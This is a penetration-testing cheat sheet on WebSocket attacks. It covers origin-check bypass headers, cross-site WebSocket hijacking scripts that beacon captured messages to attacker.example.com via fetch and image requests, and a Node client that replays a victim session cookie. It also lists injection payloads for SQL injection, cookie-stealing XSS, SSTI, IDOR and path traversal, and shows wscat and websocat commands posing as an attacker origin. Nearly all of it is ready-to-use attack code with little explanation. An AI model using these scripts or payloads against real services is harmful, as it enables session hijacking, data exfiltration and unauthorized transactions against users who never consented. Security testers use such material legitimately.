---
title: "WebSocket Security Cheat Sheet: Hijacking and Message Testing"
description: >-
  WebSocket security tests for handshake origins, cross-site hijacking, authentication, message injection and protocol checks with Burp and wscat.
icon: comments
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# WebSocket

## WebSocket — Cheat Sheet

{% hint style="info" %}
**What is WebSocket?**

WebSockets establish a persistent bidirectional connection after an HTTP handshake. Security depends on authenticating that connection, checking browser origins where relevant, and enforcing authorization on every message rather than only on the initial upgrade.
{% endhint %}

<details open>

<summary>Handshake &amp; Origin Validation</summary>

{% code title="RFC 6455 client handshake" overflow="wrap" %}
```http
GET /chat HTTP/1.1
Host: target.example.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://target.example.com
```
{% endcode %}

{% code title="Origin allowlist test" overflow="wrap" %}
```http
Origin: https://attacker.example.com
```
{% endcode %}

{% code title="Origin regex / suffix bypass" overflow="wrap" %}
```http
Origin: https://target.example.com.attacker.example.com
```
{% endcode %}

{% code title="Origin substring bypass" overflow="wrap" %}
```http
Origin: https://eviltarget.example.com
```
{% endcode %}

{% code title="Null/absent Origin handling" overflow="wrap" %}
```http
GET /chat HTTP/1.1
Host: target.example.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
```
{% endcode %}

{% code title="Sandboxed-iframe origin" overflow="wrap" %}
```http
Origin: null
```
{% endcode %}

</details>

<details open>

<summary>Cross-Site WebSocket Hijacking (CSWSH)</summary>

{% code title="Cookie-authenticated WS, no Origin check" overflow="wrap" %}
```html
<script>
  var ws = new WebSocket('wss://target.example.com/chat');
  ws.onopen = function () { ws.send('READY'); };
  ws.onmessage = function (e) {
    fetch('https://attacker.example.com/exfil?d=' + encodeURIComponent(e.data));
  };
</script>
```
{% endcode %}

{% code title="Data exfiltration via hijacked socket" overflow="wrap" %}
```html
<script>
  var ws = new WebSocket('wss://target.example.com/chat');
  ws.onopen = function () {
    ws.send(JSON.stringify({action:'getChatHistory'}));
  };
  ws.onmessage = function (e) {
    new Image().src = 'https://attacker.example.com/c?d=' + btoa(e.data);
  };
</script>
```
{% endcode %}

{% code title="Node.js ws library" overflow="wrap" %}
```javascript
const WebSocket = require('ws');
const ws = new WebSocket('wss://target.example.com/chat', {
  headers: { Cookie: 'session=VICTIM_SESSION_COOKIE', Origin: 'https://attacker.example.com' }
});
ws.on('open', () => ws.send('{"action":"whoami"}'));
ws.on('message', d => console.log('RECV:', d.toString()));
```
{% endcode %}

{% code title="Origin: null exploitation" overflow="wrap" %}
```html
<iframe sandbox="allow-scripts" srcdoc="&lt;script&gt;new WebSocket('wss://target.example.com/chat').onmessage=e=&gt;top.postMessage(e.data,'*')&lt;/script&gt;"></iframe>
```
{% endcode %}

{% code title="Token-in-query auth" overflow="wrap" %}
```html
<script>
  var ws = new WebSocket('wss://target.example.com/chat?token=' + (new URLSearchParams(location.search)).get('t'));
  ws.onmessage = e => fetch('//attacker.example.com/x?d=' + encodeURIComponent(e.data));
</script>
```
{% endcode %}

</details>

<details open>

<summary>Authentication &amp; Message Injection</summary>

{% code title="SQLi via WS message body" overflow="wrap" %}
```json
{"action":"auth","token":"' OR '1'='1"}
```
{% endcode %}

{% code title="DOM XSS via broadcast message" overflow="wrap" %}
```json
{"action":"setUser","username":"<img src=x onerror=alert(document.cookie)>"}
```
{% endcode %}

{% code title="Authorization test (IDOR)" overflow="wrap" %}
```json
{"action":"getProfile","userId":1337}
```
{% endcode %}

{% code title="Per-message authZ / privesc" overflow="wrap" %}
```json
{"action":"admin.deleteUser","userId":42}
```
{% endcode %}

{% code title="Auth bypass over WS" overflow="wrap" %}
```json
{"username":"admin","password":"' OR 1=1-- -","action":"login"}
```
{% endcode %}

{% code title="Pub/sub channel authorization" overflow="wrap" %}
```json
{"action":"subscribe","channel":"../admin/notifications"}
```
{% endcode %}

</details>

<details open>

<summary>Message Tampering &amp; Protocol Abuse</summary>

{% code title="Business-logic tampering" overflow="wrap" %}
```json
{"action":"transfer","from":"victim","to":"attacker","amount":0.01}
```
{% endcode %}

{% code title="Mass-assignment / price tampering" overflow="wrap" %}
```json
{"action":"updateCart","itemId":99,"price":0.00}
```
{% endcode %}

{% code title="Format-string / fuzzing" overflow="wrap" %}
```json
{"action":"message","text":"%n%n%n%s%s%s"}
```
{% endcode %}

{% code title="SSTI via WS message" overflow="wrap" %}
```json
{"action":"render","template":"${7*7}"}
```
{% endcode %}

{% code title="DoS / missing size limits" overflow="wrap" %}
```text
AAAAAAAAAA...(large payload, e.g. 10MB single frame)
```
{% endcode %}

{% code title="Protocol conformance fuzzing" overflow="wrap" %}
```json
{"action":"ping","data":"\ud800"}
```
{% endcode %}

</details>

<details open>

<summary>Tooling — wscat &amp; Burp Suite</summary>

{% code title="wscat interactive client" overflow="wrap" %}
```bash
wscat -c wss://target.example.com/chat -H "Origin: https://attacker.example.com" -H "Cookie: session=VICTIM_SESSION"
```
{% endcode %}

{% code title="wscat scripted single message" overflow="wrap" %}
```bash
wscat -c wss://target.example.com/chat --no-check -x '{"action":"whoami"}'
```
{% endcode %}

{% code title="websocat CLI" overflow="wrap" %}
```bash
websocat -H='Origin: https://attacker.example.com' wss://target.example.com/chat
```
{% endcode %}

{% code title="Burp Suite WebSocket Repeater" overflow="wrap" %}
```text
Proxy > WebSockets history  →  right-click frame  →  Send to Repeater  →  edit JSON  →  Send
```
{% endcode %}

{% code title="Burp live frame interception" overflow="wrap" %}
```text
Proxy > Options > Intercept WebSocket messages (client-to-server / server-to-client)
```
{% endcode %}

</details>
